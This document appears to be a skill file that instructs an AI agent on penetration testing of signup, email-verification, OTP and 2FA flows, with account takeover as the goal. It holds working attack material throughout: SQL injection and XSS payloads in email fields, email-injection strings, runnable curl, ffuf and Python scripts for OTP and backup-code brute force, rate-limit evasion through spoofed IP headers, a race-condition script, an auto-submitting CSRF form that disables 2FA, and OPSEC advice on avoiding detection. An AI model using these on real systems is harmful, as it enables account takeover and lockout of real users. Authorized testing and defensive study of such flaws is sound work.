---
name: registration_otp_2fa_bypass
description: >
  Exploit weaknesses in registration/signup, email verification, OTP, and 2FA/MFA
  flows during authorized penetration testing — duplicate registration & email
  normalization tricks, mass assignment, SQLi/XSS in email/username fields, DoS,
  path overwrite, email-verification bypass, OTP bypass (response manipulation,
  brute force, race conditions, default/null codes), and full 2FA bypass/disable
  (session mixing, cross-account token reuse, parameter omission, OAuth,
  password-reset auto-login) — to reach account takeover (ATO) and pre-ATO.
---

# Registration, OTP & 2FA Bypass

You are helping a penetration tester exploit weaknesses in the account-lifecycle flows of a target
application: **registration/signup**, **email verification**, **OTP (one-time password)**, and
**two-factor authentication (2FA/MFA)** — setup, verification, and disabling. These flows sit at the
trust boundary between an anonymous visitor and an authenticated account, so a single logic gap here
often escalates straight to **account takeover (ATO)**, **pre-account-takeover (pre-ATO)**, or
mass-victim impact. All testing is under explicit written authorization and must stay inside
`scope/SCOPE.md`.

Three linked stages, each with its own failure modes:

- **Registration** — the account-creation primitive. Failures: duplicate registration / user
  overwrite, email-parser vs. duplicate-check mismatches (case, unicode, plus-addressing, routing,
  HPP), mass assignment of privileged fields, SQLi/XSS in email/username, long-string DoS, path
  overwrite via reserved usernames, registration CSRF, weak password policy.
- **Email verification** — proof the registrant owns the address. Failures: no server-side gate
  (forced browsing), response/status manipulation, non-expiring/reusable tokens not bound to the
  email, invite/verification links leaked in API responses, OAuth linking without verification,
  host-header injection to steal the verification link.
- **OTP / 2FA** — the second-factor gate. Failures: response manipulation, missing rate limit
  (brute force), default/null/blank codes, code leaked in response, cross-account (integrity) code
  reuse, race conditions, direct-request/referrer bypass, session mixing between multi-step auth,
  parameter omission, method tampering, IP-spoof trust, password-reset auto-login, alternative/older
  endpoints, and disable-2FA flaws (no re-auth, CSRF, clickjacking, settings overwrite).

**Impact tiers:** targeted ATO (host-header link theft, CSRF, session mixing needing victim
interaction) → **silent** ATO (predictable/leaked codes, cross-account token reuse, OAuth pre-ATO) →
**mass** ATO / DoS (recipient injection, unauthenticated sensitive-action endpoints, account-lockout
DoS on arbitrary victims).

## Prerequisites

- Registration, verification, OTP, and/or 2FA endpoints in scope (e.g. `/register`, `/signup`,
  `/api/register`, `/verify-email`, `/verify-otp`, `/login/confirm`, `/api/2fa/verify`,
  `/settings/auth`, `/two-factor/set`).
- **Two test accounts** (attacker + victim, or two mailboxes you control) — needed to prove
  cross-account token reuse, session mixing, duplicate registration, and pre-ATO safely on assets
  you own.
- Two mailboxes / throwaway email services (ProtonMail, getairmail, temp-mail.org, mailinator) to
  own both "attacker" and "victim" sides.
- Burp Suite (intercept + modify request **and** response; Intruder / Turbo Intruder for brute force
  and race conditions).
- An attacker-controlled server or Burp Collaborator (host-header link capture, XSS/CORS backup-code
  exfiltration).
- Optional: `curl`, `ffuf`, a second browser/container profile for parallel sessions.

## Attack Surface

Map every place the app creates an account, proves ownership of an identifier, or challenges for a
second factor.

**Registration / signup**
- `POST /register`, `/signup`, `/api/register`, `/users`, `/account/create` — JSON or form-encoded.
- Fields worth abusing: `email`, `username`, `name` / `firstName` / `lastName`, `password`, and any
  hidden/extra field (`role`, `is_staff`, `is_superuser`, `is_admin`, `verified`) for mass
  assignment.
- Profile-on-path routing (`/{username}`) → reserved-name / path-overwrite surface.
- Invite / "add member" flows in Organizations/Teams/Workspaces (invite key leaked in API response).

**Email verification**
- `GET /confirmemail?userId=...&token=...`, `/verify?token=...`, verify-code POST endpoints.
- "Change email" in account settings (re-issues verification; token binding/expiry bugs live here).
- Response bodies of signup / resend / invite requests (verification link or code leaked inline).
- OAuth "Sign in with Google/Facebook" that auto-links to an existing email account.

**OTP / phone / 2FA**
- OTP send + verify endpoints (registration OTP, login OTP, phone verification).
- 2FA setup (`/settings/auth`, `/two-factor/set`, QR/secret provisioning), verify
  (`/api/2fa/verify`, `/login/confirm`), and disable.
- Backup/recovery codes generation & display endpoint.
- The window **after password, before OTP**: JSON responses that already leak `workspaces`,
  `teams`, tokens, or a session cookie usable pre-2FA.
- Alternative login paths for the same account (phone, OAuth, older `/v1/` `/v2/` API, old
  subdomains) that may not enforce 2FA.
- Account-recovery / "lost my device" paths (2FA back door by design).

## Methodology

1. **Enumerate the surface.** Register a test account and capture every request/response across
   signup → email verification → login → OTP → 2FA setup/verify/disable. Note which checks are
   client-side vs. server-side.
2. **Establish the protection type before choosing payloads.** For each control, classify it (see
   the "How to identify the protection" tables per technique). Frontend-only validation → replay via
   Burp. Backend regex/WAF → pivot to a payload class the regex misses. DB unique constraint →
   pivot from "create duplicate" to "poison reset/verification".
3. **Registration attacks first.** Duplicate registration + email-normalization tricks, mass
   assignment, SQLi/XSS in email/username, DoS, path overwrite, weak password, registration CSRF.
4. **Email-verification attacks.** Forced browsing, response manipulation, token reuse/non-expiry
   across email changes, leaked links, OAuth linking, host-header injection.
5. **OTP / 2FA attacks.** Work the bypass catalog below, cheapest first (response manipulation,
   null/default codes, parameter omission) before expensive ones (brute force, race conditions).
6. **Chain toward ATO / pre-ATO.** A duplicate-registration or verification bug that yields the
   victim's login, or a 2FA bypass on a known-credential account, is the finding — record the exact
   chain.
7. **Log evidence** for each confirmed step (request/response pair, timing for blind SQLi/race,
   Collaborator hit) and hand the candidate back to the orchestrator with a reproduction.

> **Recon tip — Organizations/Teams/Workspaces:** in HTTP history, focus on responses returned
> **after the password, before OTP/2FA**. If JSON such as `"workspaces"` or `"teams"` already
> appears there, the architecture likely has a logical flaw and those endpoints probably don't
> re-check 2FA state — a strong lead for API-level 2FA bypass.

**Assess the OTP/2FA implementation before attacking** — answer these first, they dictate which
bypass class is worth the effort:
- Code format? (4-digit → 10k space, 6-digit → 1M, alphanumeric, backup-code length)
- Rate limit on verify attempts? Per-session, per-account, or per-IP?
- Does the code expire, and how fast? Does requesting a new code invalidate the old one?
- Is there a "remember this device" option, and is its token predictable/reusable/transferable?
- Are backup codes available, and do they have a separate (weaker) rate limit?
- Are there alternative auth paths (OAuth/SSO, ROPC, mobile API, older `/v1`/`/v2`) that skip 2FA?

## Techniques

### 1. Duplicate Registration / User Overwrite
Create a second account with the **same** email/username/phone as an existing one without disturbing
the original, gaining the target's privileges — or overwrite/conflict the original so login lands on
the attacker's record. Register `abc@gmail.com`, log out, re-register the same identifier with a
different password, complete signup, then log in with the new password.

**Email-normalization / parser-mismatch payloads** (backend normalizes differently from the
duplicate-check):
- **Case variation:** `Abc@gmail.com`, `MAybeeEE@GmaiL.coM`
- **Plus-addressing:** `victim+1@gmail.com`
- **Whitespace / null bytes:** `attckertest1@gmail.com a`, `...%00@`, `...%09@`, `...%20@`,
  `evil.com%00@victim.c`, `victim@gmail.com\n`
- **Routing tricks:** `victim@gmail.com@attacker.com`, `victim@attacker.com@gmail.com`
- **CRLF / CC / BCC injection:** `victim@mail.com%0A%0Dcc:hacker@mail.com` (also `bcc:`)
- **Array / HPP:** `{"email":["victim@mail.com","hacker@mail.com"]}`,
  `email=victim@mail.com&email=hacker@mail.com`, `email=victim@mail.com&Email=attacker@mail.com`
- **Separators / delimiters:** `,` `|` `%20` `:` and quote/CRLF variants between two addresses
- **Unicode normalization mismatch:** dotless `ı` vs `i`, Cyrillic `е/а/і` vs Latin, fullwidth
  `＠ ． ｇｍａｉｌ．ｃｏｍ` — e.g. `vіctim@gmail.com`, `victim＠gmail.com`, `victim@gmаil.com`
- **Malformed:** no domain (`victim`), no TLD (`victim@xyz`)

Related chains: **Duplicate-registration → password-reset redirect** (app says "email exists,
reset?" → combined with an email trick or header injection the reset link reaches the attacker) and
**verify-then-conflict delete** (register a customized-case email you can verify, causing a DB
conflict that denies the victim their JWT).

### 2. Mass Assignment During Registration
The registration JSON accepts unexpected fields bound straight to the model. Add privileged fields:
```json
POST /api/register
{"email":"attacker@mail.com","password":"password123",
 "role":"admin","is_staff":true,"is_superuser":true}
```
Also try `is_admin`, `verified`, `email_verified`, `account_type`.

### 3. SQL Injection via Email Field
Filters often miss the RFC-legal **quoted local part**. Fingerprint, then inject:
```
a@a.com                 → valid (baseline)
asd'a@a.com             → rejected (single-quote filtered)
"asd'a"@a.com           → accepted? (quote wrapper bypasses filter)
"1-'or'1'='1"@email.com → OR-based test
"a'-IF(LENGTH(database())>9,SLEEP(7),0)or'1'='1"@a.com   → blind time-based
```
Confirm with a response delay equal to the `SLEEP` value. The same quoted-local-part trick smuggles
XSS: `"><svg/onload=alert(1)>"@email.com`.

### 4. XSS & HTML Injection in Signup Fields
Payloads into `username` / `name` / `email`, then check the reflected error page / profile render
(view source for encoding):
```
<svg/onload=confirm(1)>
"><img src=x onerror=alert(document.domain)>
<script>alert(1)</script>
"><svg/onload=confirm(1)>"@x.y          (email context)
test+(<script>alert(1)</script>)@example.com
```
Reflected XSS on an error page with no CSRF token → attacker can force it on a victim (real case:
Shopify First/Last Name reflected unescaped → `/admin` access).

### 5. Long-String DoS at Name/Password Field
Submit a very long string (~100k chars) in `password` or `name`; a naive server hashes it and
returns `500` / hangs. Client-side length limit → replay via Burp. `400` = backend validation
present; `500` / large delay = vulnerable (CPU/memory in the hashing step).

### 6. Path Overwrite via Reserved Username
If profiles render at `/{username}`, register reserved names and then visit that path:
`index.php`, `login.php`, `signup.php`, `register.php`, `admin.php`, `dashboard`,
`../../../../index.php`. If your profile occupies the real page → vuln (and `../` success = path
traversal). Impact: hijack/deny core pages.

### 7. Registration CSRF
No CSRF token on signup → force a victim to create an account seeded with the **attacker's** email;
data the victim later enters lands in an account the attacker can access.

### 8. Account Linking Without Verification
App links a new OAuth identity to an account without proving ownership → attacker links the victim's
account to their own OAuth and takes control.

### 9. Weak Password / Credential Policy
Check acceptance of: weak passwords (`123456`), username == email, password == email, and improperly
implemented reset/change features.

### 10. Rate Limit on Account Creation
Send the signup request through Intruder with an email list; if the server keeps returning `200`/
creating accounts with no throttle → rate-limit finding (spam/resource abuse).

## Bypass Methods

### A. Email Verification Bypass
- **Forced browsing** — reach post-verification pages (`/dashboard`, `/home`, `/account/settings`,
  `/profile`) with an unverified account.
- **Response / status manipulation** — flip `403→200`, `{"verified":false}→true`,
  `{"status":"pending"}→"active"`, `{"status":false}→true`.
- **Token reuse / non-expiry across email change** — register `attacker@`, don't open the link;
  change email to `victim@`; open the **old** link → verifies `victim@` (Shopify $15k: mailer sent
  the new-email link to the old address). Variant: keep an old, never-expiring activation link to
  overwrite/steal the victim's re-created account.
- **A→B→A email-change round-trip** — verify Email B, switch back to Email A, and A shows verified
  with no new link sent.
- **Invite / verification link leaked in API response** — e.g. WordPress.com
  `GET /rest/v1.1/sites/{siteId}/invites?status=all` returns `invite_key` + `link`; open it to
  register as the invitee without mailbox access. Always check signup/resend/invite response bodies.
- **OAuth linking bypass** — sign up `victim@` via email, then Google/Facebook OAuth with the same
  email auto-links and logs in without verification (Badoo/Bumble; GitLab Salesforce OAuth).
- **Host-header injection** — in the verification request set `Host: COLLABORATOR`; if rejected,
  keep the real Host and add `X-Forwarded-Host`, `X-Host`, `Forwarded: host=`, or a `Referer` to
  your Collaborator, to steal the link.
- **Race condition** — fire 20–50 identical register requests at once; watch for multiple accounts /
  tokens / user IDs.

### B. OTP Bypass
- **Response manipulation** — capture a *successful* OTP response, then replay a *wrong* OTP and edit
  the response (`status:0→1`, `false→true`).
- **Missing rate limit → brute force** — no throttle on verify → Intruder/Turbo Intruder the code;
  watch for `200`/`302`. Also request-OTP on one side while brute-forcing the other so a value
  matches mid-run.
- **Default codes** — `111111`, `123456`, `000000`, `4242`.
- **Null / blank / arbitrary** — `null`, `000000`, `0`, `-1`, `9999999`, `[]`, `{}`, `%00`, blank.
- **Leakage** — OTP or 2FA secret present in the send/verify response.
- **Integrity (cross-account) reuse** — use an OTP issued to *your* account to satisfy the victim's
  verify.
- **OTP-in-JSON list** — submit an array of all candidates:
  `{"code":["1000","1001",...,"9999"]}`.
- **Reuse across accounts by phone swap** — request OTP for your own number in Repeater, then reuse
  that OTP to register a different/non-existent number.
- **Race condition** — concurrent verify requests (Turbo Intruder) to slip past a check-then-act
  window.

### C. 2FA / MFA Bypass
**Routing & session**
- **Direct endpoint access** — navigate straight to the post-2FA page (`/dashboard`) without the
  code.
- **Referrer spoofing** — set `Referer` as if from the 2FA success page.
- **Session mixing / misconfigured permissions** — run attacker + victim flows in one session; pass
  2FA on the attacker side, then advance the victim flow (back-end only set a "passed 2FA" boolean
  on the session).
- **Session cookie mixing / desync** — on an enforcement/lock screen, swap security cookies/tokens
  between two live sessions to trigger a fail-open.

**Tokens & codes**
- **Old code not invalidated** — request a new code, old one still works; or reuse a used code; or
  use a code from an old (rotated) 2FA secret.
- **Cross-account token/OTP misassociation** — extract a valid token/authcode from your account,
  substitute it (and the OTP) into the victim's verify request.
- **Leak in response** — 2FA code returned in any HTTP response.
- **Verification/activation link → profile** — an old signup/reset link grants profile access,
  skipping 2FA.

**Brute force**
- No rate limit; response-difference even after lockout (correct code → `200`); slow brute force;
  counter reset via "resend"; client-side-only lockout; decoy requests; **rate-limit bypass via
  empty extra param** (`RAREPARA=`).

**Logic / parameter / method**
- **Parameter omission** — delete the code / `request_id` param entirely from the JSON/POST body
  (not just blank it).
- **Method tampering** — switch `POST→GET/PUT/DELETE`; code may appear in the response or the check
  is skipped.
- **IP spoof trust** — `X-Forwarded-For: 127.0.0.1`, `X-Client-IP` — legacy paths skip 2FA for
  localhost; also try to spoof the victim's IP for "remember me".
- **Incomplete session upgrade** — compare tokens issued after password vs. after 2FA; if identical,
  use the pre-2FA token to hit internal routes.
- **Signup-endpoint confusion** — send a *signup* request with the victim's correct email+password;
  some signup paths auto-login and skip 2FA.
- **IDN/normalization shared seed** — create a lookalike-unicode account, enable 2FA, and try its
  code against the victim if the server normalizes emails to a shared seed.
- **Mode/field tampering** — change `"mode":"sms"→"email"`, `"secureLogin":true→false`.
- **JS analysis** — grep loaded `.js` on the 2FA page for `otp`, `bypass`, `default_code`,
  `test_mode`.
- **Older versions / alt methods** — old subdomains, `/v1/` `/v2/` APIs, phone/OAuth login paths
  that never added 2FA.
- **Random timeout** — two quick wrong attempts sometimes drop the challenge.
- **Cookie surgery** — remove the cookie portion responsible for 2FA.

**Recovery / password-reset auto-login**
- Reset password → many apps auto-login or disable 2FA afterward; brute force 2FA after reset when
  no rate limit; "lost my device" recovery as a low-verification back door.

### D. Disable / Setup 2FA Abuse
- **No re-auth** — disable 2FA with a wrong/blank password; or pass null chars in the token to
  override (submit twice). Look for **alternative endpoints** (`/two-factor/set`, `update`, `set`,
  `add`) that skip the password prompt the disable UI enforces.
- **Settings overwrite** — if you can't *delete* 2FA (needs password), *add/modify* it: bind a new
  phone/TOTP to the victim's session, overwriting their factor.
- **CSRF** — no token on the disable request → force the victim to disable their own 2FA.
- **Clickjacking** — iframe the disable page → social-engineer the click.
- **Backup-code abuse** — codes reusable, static across regenerations, or stealable via CORS/XSS from
  the backup-code endpoint (username+password known → full 2FA bypass).
- **Setup logic flaws** — secret not rotated / still obtainable after enable; response-manipulate a
  wrong setup code to "success" (can lock the victim out); IDOR on 2FA setup — enable 2FA on a
  victim's ID from your session (`/api/2fa/verify` with victim's ID).
- **Sessions not invalidated** — enabling 2FA / changing security state doesn't kill other live
  sessions; pre-2FA hijacked session keeps full access.

### E. Pre-Account-Takeover (pre-ATO)
Register with the victim's email+password *before* they sign up; when the victim later joins (often
via OAuth on the same email), they land in the attacker's account. Enabling 2FA / not requiring email
verification amplifies this (attacker enables 2FA, victim locked out even after password reset).

### F. Account-Lockout DoS via 2FA
On the verify path, swap the user identifier (`userid`/`email`/cookie) to a victim's and submit wrong
codes to trip their lockout — DoS without knowing their password.

## Practical PoCs & Commands

Runnable examples for the OTP/2FA bypass classes above. Replace `TARGET`, `SESSION`, and endpoint
paths with the real values; `POST_LOGIN_SESSION` is the cookie issued after password but before the
second factor.

### Response / status manipulation (intercept the *response* in Burp)
```http
# Failed → modify to success
HTTP/1.1 403 Forbidden                      HTTP/1.1 200 OK
{"success": false, "error": "Invalid code"} →  {"success": true}

# Body flags
{"authenticated": false, "mfa_verified": false} → {"authenticated": true, "mfa_verified": true}

# Redirect
Location: /2fa/verify?error=invalid  →  Location: /dashboard
```

### Direct navigation / API-version / subdomain bypass
```bash
# Post-login (pre-2FA) session against authenticated endpoints
for p in /dashboard /api/user/profile /account/settings \
         /api/v1/user/profile /api/v2/user/profile /mobile/api/user/profile; do
  curl -s -H "Cookie: session=POST_LOGIN_SESSION" "https://TARGET$p" -o /dev/null -w "$p %{http_code}\n"
done
# Alternate hosts
curl -s -H "Cookie: session=POST_LOGIN_SESSION" "https://api.TARGET/user/profile"
curl -s -H "Cookie: session=POST_LOGIN_SESSION" "https://old.TARGET/dashboard"
```

### Null / empty / array / parameter-name variation
```bash
curl -s -X POST -H "Cookie: session=SESSION" -d "code="        "https://TARGET/verify-2fa"
curl -s -X POST -H "Cookie: session=SESSION" -H "Content-Type: application/json" -d '{"code": null}' "https://TARGET/verify-2fa"
curl -s -X POST -H "Cookie: session=SESSION" -H "Content-Type: application/json" -d '{"code": true}' "https://TARGET/verify-2fa"
# Array — some backends accept if ANY element matches
#   {"code": ["000000","111111","222222","333333"]}
# Try alternate parameter names:
#   otp= | one_time_code= | mfa_code= | verification_code= | token=
```
Also check the OTP isn't leaked in the send response or JS:
```bash
curl -s -X POST -H "Cookie: session=SESSION" -d "method=sms" "https://TARGET/send-otp" | grep -iE "otp|code|token|verify"
curl -s "https://TARGET/static/app.js" | grep -iE "otp|bypass|default_code|test_mode|code.*=.*[0-9]"
```

### OTP brute-force
```bash
# 4-digit (10k) with ffuf
ffuf -u "https://TARGET/verify-2fa" -X POST \
  -H "Cookie: session=POST_LOGIN_SESSION" -H "Content-Type: application/x-www-form-urlencoded" \
  -d "code=FUZZ" -w <(seq -w 0000 9999) -mc 200,302 -rate 50
```
```python
# 6-digit (1M) — stop on success
import requests
url, cookies = "https://TARGET/verify-2fa", {"session": "POST_LOGIN_SESSION"}
for code in range(1000000):
    r = requests.post(url, cookies=cookies, data={"code": f"{code:06d}"})
    if r.status_code in (200, 302) and "dashboard" in r.text:
        print(f"[+] Valid OTP: {code:06d}"); break
```

### Rate-limit bypass while brute-forcing
```python
# 1) IP-spoof headers, rotated per request
import random
def spoof(): 
    ip = ".".join(str(random.randint(1,255)) for _ in range(4))
    return {h: ip for h in ("X-Forwarded-For","X-Originating-IP","X-Remote-IP","X-Client-IP","X-Real-IP")}

# 2) Session rotation (limit tracked per-session): every N tries, logout→login→re-request OTP
# 3) Resend resets counter: every N tries, POST /resend-otp then continue
```
```python
# 4) HTTP/2 single-packet race (Turbo Intruder) — many codes in one packet
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=1, engine=Engine.BURP2)
    for code in range(1000000):
        engine.queue(target.req, f"{code:06d}", gate='race1')
        if code % 100 == 99:
            engine.openGate('race1'); engine.complete(timeout=10)
```

### Backup codes
```bash
# Brute-force 8-digit backup codes (often no separate rate limit from OTP)
ffuf -u "https://TARGET/verify-backup" -X POST -H "Cookie: session=POST_LOGIN_SESSION" \
  -d "backup_code=FUZZ" -w <(seq -w 00000000 99999999) -mc 200,302 -rate 100
# Reuse test: submit a valid code twice — if still accepted the second time → reusable
```

### Session / trusted-device state
```bash
# Trusted-device token: capture on "remember me", then reuse without 2FA
curl -sI "https://TARGET/verify-2fa" -H "Cookie: session=SESSION" -d "code=123456&remember=true" | grep -i set-cookie
curl -s -H "Cookie: session=SESSION; device_token=STOLEN_TOKEN" "https://TARGET/dashboard"
# Sessions not invalidated on 2FA enable: does a pre-enable stolen session still work?
curl -s -H "Cookie: session=OLD_STOLEN_SESSION" "https://TARGET/dashboard"
# Session fixation: token set before 2FA and NOT rotated after → pre-2FA cookie becomes 2FA-verified
```

### Alternative auth paths
```bash
# OAuth ROPC (Resource Owner Password Credentials) grant — bypasses 2FA entirely if enabled
curl -s -X POST "https://IDP/token" \
  -d "grant_type=password&username=USER&password=PASS&client_id=APP"
# If an access token comes back → 2FA bypassed.  Also: password reset that auto-logs-in / disables 2FA.
```

### CSRF on 2FA disable
```html
<form method="POST" action="https://TARGET/account/2fa/disable"><input type="hidden" name="confirm" value="true"></form>
<script>document.forms[0].submit();</script>
```

### Race conditions
```python
# TOCTOU on verify: fire many attempts at once (server checks code before incrementing failures)
import threading, requests
url, cookies, hits = "https://TARGET/verify-2fa", {"session":"POST_LOGIN_SESSION"}, []
def go(c):
    r = requests.post(url, cookies=cookies, data={"code": f"{c:06d}"})
    if r.status_code == 302 or "dashboard" in r.text: hits.append(c)
ts = [threading.Thread(target=go, args=(c,)) for c in range(100)]
[t.start() for t in ts]; [t.join() for t in ts]
print("[+]", hits)
# Email-change race: trigger email-OTP send, simultaneously change account email to attacker's —
# the code may be delivered to the new (attacker) address.
```

## Troubleshooting

- **Rate limiting blocks brute-force immediately** → IP-rotation headers, session rotation
  (logout→login), request a new code to reset the counter, HTTP/2 single-packet (Turbo Intruder),
  slow to 1 req/s, or try a different endpoint version (`/v1` vs `/v2`).
- **Account locks after failed attempts** → check whether lockout is temporary / per-session vs
  per-account; switch 2FA method (backup vs SMS vs TOTP); pivot to non-brute-force classes (response
  manipulation, direct navigation, OAuth).
- **Response manipulation doesn't work** → server-side validation is correct; pivot to brute-force
  with rate-limit bypass, session attacks, OAuth/ROPC, password-reset chain, or CSRF on disable.
- **No alternative auth methods visible** → grep page source for hidden OAuth/SSO buttons, mobile
  API endpoints, older API versions; check whether password reset disables 2FA.
- **TOTP can't be brute-forced in time** → codes rotate every 30s; check for a wide accepted window
  (±1/±2 steps); otherwise focus on response manipulation, direct navigation, session attacks,
  static backup-code brute-force, or an exposed TOTP secret (account export/backup/API).

## OPSEC Notes

- **Response manipulation** is invisible server-side — it only changes what the client receives, so
  it won't show as a failed auth in logs.
- **Direct-navigation** attempts may be logged as unauthorized access.
- **OTP/backup brute-force** generates many failed attempts → triggers account lockout on most modern
  apps, and is noisy in logs.
- **Rate-limit bypass via header manipulation** (X-Forwarded-For, etc.) may be detectable by a WAF.
- **CSRF on 2FA disable** requires victim interaction.
- **OAuth ROPC** attempts are logged at the token endpoint.

## Validation

Confirm a real, security-relevant bug and rule out false positives before reporting:

- **Duplicate registration:** prove the second account actually authenticates (log in with the new
  password) **and** either grants the target's context or overwrites/denies the original — a mere
  "signup succeeded" without login isn't the finding. A DB unique-constraint block means pivot, not
  vuln.
- **Email/OTP/2FA bypass via response manipulation:** verify the *server state* changed, not just the
  client view — re-request the resource in a fresh session / different client and confirm access
  persists. A flipped response that a page-reload reverts is client-side theater.
- **Brute force / rate limit:** confirm the server truly accepted a correct-but-unauthorized code
  (`200`/session issued), not just that requests weren't throttled. Distinguish "no rate limit"
  (lower severity) from "no rate limit → code guessed → auth bypass" (high).
- **Blind SQLi in email:** require a consistent, repeatable `SLEEP`-length delay with a control
  (non-sleeping payload) to exclude network jitter.
- **Cross-account token/OTP reuse:** show the code was issued to *your* account and accepted for the
  *victim's* — the same code failing normally elsewhere strengthens it.
- **Host-header / link theft:** confirm the injected host actually appears in the delivered link
  (Collaborator hit), not merely reflected in the response.
- **XSS:** confirm execution in a victim context (not your own reflected input in a sandbox), and
  check output encoding in view-source before claiming.
- **Verification/2FA "bypass":** re-check whether the account had reduced privileges while
  unverified — bypassing a gate that granted nothing isn't impactful; tie it to a concrete action
  (change email, read PII, `/admin`).
- **Two independent identities:** prove cross-account and pre-ATO flaws only on accounts/mailboxes
  you control; never against a real third party.
- **Reproduce clean:** capture the exact request/response pair (and timing/Collaborator evidence) so
  the validator agent can reproduce independently.

## References
- HackerOne: #187714, #738569, #223854, #196989, #470206, #119090, #905692, #97609, #262830,
  #1040047, #617896, #737169, #1074047, #791775, #300305, #774050, #1406471, #649533, #810880,
  #665722, #178293, #1747978, #2315420, #1465277, #670329, #783258, #113953, #100509, #587910,
  #695041, #1276373, #1060518, #121696
- GitLab work-items 121666; Bugcrowd VRT #203 / #289
- Shopify email-confirmation bypass ($15,000); GitLab Salesforce OAuth bypass; Badoo/Bumble OAuth
  pre-ATO
- Write-ups: "Duplicate Registration — The Twinning Twins"; "User Account Takeover via Signup
  Feature"; "Bypassing Email Filter which leads to SQL Injection"; "Logical Flaw Resulting Path
  Hijacking"; "Long String DoS"; sallam.gitbook.io/sec-88 registration#otp-bypass
